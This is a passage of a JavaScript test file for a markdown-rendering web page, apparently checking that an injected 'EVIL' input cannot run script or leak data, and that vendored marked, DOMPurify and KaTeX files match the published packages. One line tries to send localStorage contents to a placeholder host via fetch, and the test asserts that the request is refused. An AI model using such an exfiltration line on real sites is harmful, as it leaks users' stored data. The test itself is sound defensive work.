      box.querySelector('a').click();
      const sent = await fetch('https://example.com/?key=' + localStorage.library, { mode: 'no-cors' }).then(() => 'sent', () => 'refused');
      await new Promise(r => setTimeout(r, 300));
      return { hacked: window.hacked ?? 'no', sent };
    }, EVIL);
    assert.deepEqual(result, { hacked: 'no', sent: 'refused' });
  });

  test('the library files in vendor/ are the published ones', () => {
    for (const [ours, theirs] of [['marked.umd.js', 'marked/lib/marked.umd.js'], ['purify.min.js', 'dompurify/dist/purify.min.js'], ['katex.min.js', 'katex/dist/katex.min.js']]) {
      assert.ok(readFileSync(new URL(`../vendor/${ours}`, import.meta.url)).equals(readFileSync(new URL(`../node_modules/${theirs}`, import.meta.url))), ours);
    }
  });
});
